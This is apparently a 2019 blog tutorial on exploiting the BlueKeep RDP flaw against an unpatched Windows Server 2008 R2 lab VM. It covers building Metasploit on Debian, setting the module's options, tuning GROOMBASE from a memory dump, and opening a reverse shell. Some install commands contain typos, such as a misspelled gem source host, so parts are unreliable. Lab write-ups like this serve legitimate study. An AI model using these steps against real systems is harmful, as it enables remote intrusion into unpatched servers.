---
title: "BlueKeep-ing From a clean Debian 10 Install"
date: 2019-11-20
categories: 
  - "new-vulnerabilities"
  - "old-vulnerabilities"
tags: 
  - "bash"
  - "bluekeep"
  - "exploit"
  - "geek"
  - "hacking"
  - "kali"
  - "kernel"
  - "linux"
  - "metasploit"
  - "metasploit-framework"
  - "modules"
  - "msfconsole"
  - "privacy"
  - "rdp"
  - "system"
  - "terminal"
  - "troubleshooting"
  - "vulnerability"
  - "windows"
cover:
  image: "images/pwned.png"
---

I know the Bluekeep exploit is already available on a default install of metasploit-framework in Kali but I wanted to see what it takes to build the entire framework on a clean Debian 10 VM. So here it is:

# Setup

Debian 10 on Virtualbox

Windows 2008 R2 on Virtualbox

Both on vboxnet Virtual Network Adapter

Now as the patch for BlueKeep is already out(Thank God!) so we need to make sure our Windows Server isn't patched, and luckily(Or not, depends on which side you are on) the eval version comes unpatched. The latest update it on it is KB976902. You can check that using this command in powershell.

```
systeminfo
```

So disable automatic updates, and because the reverse shell needs to use a specific channel for connecting back to the Attacker machine we need to change the given entry in registry to 0.

```
HKLM\\SYSTEM\\CurrentControlSet\\ Control\\TerminalServer\\ WinStations\\RDP-Tcp\\fDisableCam
```

As shown here:![VirtualBox\_Windows Server 2008 R2(TARGET)\_17\_11\_2019\_07\_36\_52.png](images/virtualbox_windows-server-2008-r2target_17_11_2019_07_36_52.png)

On debian side of things I want to build the entire metasploit-framework locally, so

```
su root

apt-get update && upgrade -y

apt-get dist-upgrade
```

This will get your VM up to date. But you need a lot of packages still so lets begin

```
apt-get install ruby-dev libpq-dev libpcap-dev git unzip python python3 perl libgemplugin-ruby rubygems build-essentials libgmp-dev make patch zlib1g-dev liblzma-dev libsqlite3-dev
```

In some cases you may not need all of these but as I started with a clean system I had to else I got error during installation of gems and bundling the entire thing. Also you need to install linux-headers for your specific linux kernel and architecture. For me it was:

```
apt-get install linux-headers-4.19.0.6-all-amd64
```

All these installed you probably won't encounter a problem but in case you do, Searching for that specific error on google will almost always give you a solution. Now to the git part.

```
git clone https://github.com/rapid7/metasploit-framework.git
```

When I initially tried it, the exploit was only a pull request so not actually in the modules for that I used

```
git fetch origin pull/12283/head:bluekeep
```

```
git checkout bluekeep
```

but this won't be necessary anymore.![VirtualBox\_Debian 10(Metasploit machine)\_17\_11\_2019\_08\_15\_26.png](images/virtualbox_debian-10metasploit-machine_17_11_2019_08_15_26.png)

Now you need to Install a few gems and that can be acomplished this way.

```
gem install sqlite3 -v '1.10.4' --source 'https://runygems.org/'

gem install sqlite3 -v '1.3.13' --source 'https://runygems.org/'

Installed both just to be sure.

gem install nokogiri -v '1.10.4' --source 'https://rubygems.org'

gem install pcaprub-v '0.13.0' --source 'https://rubygems.org'

gem install pg -v '0.21.0' --source 'https://rubygems.org'

gem install bundler && bundle

```

That's all the gems that can cause a problem.  The last command will bundle everything up and get you running.![VirtualBox\_Debian 10(Metasploit machine)\_17\_11\_2019\_08\_16\_24.png](images/virtualbox_debian-10metasploit-machine_17_11_2019_08_16_24.png)

Now you can run metasploit-framework without any error(hopefully).

# Exploiting The Vuln

You know how we get there...

./msfconsole

use exploits/windows/rdp/cve\_2019\_0708\_bluekeep\_rce

set LHOST

set LPORT

set RHOST

set RPORT <target\_port(usually 3389)>

Now if we exploit now, It fails because if you cat the exploit ruby file you will see two fixed values 'GROOMBASE' and 'GROOMSIZE' corresponding to Non-Paged Pool base memory location and The amount of memory the VM has(??). These values are OS and state specific and need to be edited. But How would you find out? GROOMBASE is fine, you can dump windows server VM's memory and using rekall you can get it. Here is how:

Dumping VM's memory(Host System Windows 10 professional)

```
C:\Program Files\Oracle\VirtualBox\VBoxManage.exe debugvm "vm_name" dumpvmcore --filename=vm.memdump
```

Make sure you write your outfile to a location to which VBoxManage.exe has access, any partition without a windows install would work. Now to analyze it I used [rekall](https://github.com/google/rekall/releases), Its available for windows as an easy install and is fairly straightforward. When Installed got to the installation dirctory open a powershell terminal there and use the following command.

.\\rekall.exe -f path/to/vm.memdump pools

as shown below.![rekalnppoolpoint.PNG](images/rekalnppoolpoint.png)

You can see in our case GROOMBASE should be 0xfa8001804000 so now we edit the module and it should look like this.![groombase.PNG](images/groombase.png)

Save the module and reload\_all modules in msfconsole.

As for GROOMSIZE, I'll admit I cheated and looked up its value as used by several Experts but they all say they got to it with a bit of trial and error so GROOMSIZE should be set to 50 from within msfconsole.![VirtualBox\_Debian 10(Metasploit machine)\_20\_11\_2019\_04\_14\_11.png](images/virtualbox_debian-10metasploit-machine_20_11_2019_04_14_11.png)

![VirtualBox\_Debian 10(Metasploit machine)\_20\_11\_2019\_04\_17\_27.png](images/virtualbox_debian-10metasploit-machine_20_11_2019_04_17_27.png)![VirtualBox\_Debian 10(Metasploit machine)\_20\_11\_2019\_04\_17\_15.png](images/virtualbox_debian-10metasploit-machine_20_11_2019_04_17_15.png)

Also we know the target so set target 2 for Windows Server 2008 R2 Virtualbox VM. We are close, I you feel patient you can first use command "check" to make sure target system is vulnerable but if you Just want to see Shells go ahead and "exploit" and BAM you have a shell.![VirtualBox\_Debian 10(Metasploit machine)\_20\_11\_2019\_04\_18\_11.png](images/virtualbox_debian-10metasploit-machine_20_11_2019_04_18_11.png)

![VirtualBox\_Debian 10(Metasploit machine)\_20\_11\_2019\_04\_18\_33.png](images/virtualbox_debian-10metasploit-machine_20_11_2019_04_18_33.png)

![VirtualBox\_Windows Server 2008 R2(TARGET)\_20\_11\_2019\_04\_12\_54.png](images/virtualbox_windows-server-2008-r2target_20_11_2019_04_12_54.png)

![VirtualBox\_Debian 10(Metasploit machine)\_20\_11\_2019\_04\_19\_07.png](images/virtualbox_debian-10metasploit-machine_20_11_2019_04_19_07.png)

It feels Good the exploit is a bit more restricted for now but InfoSec has great people. We'll soon here more about this exploit.  Till Then Take care and Keep raining shells.
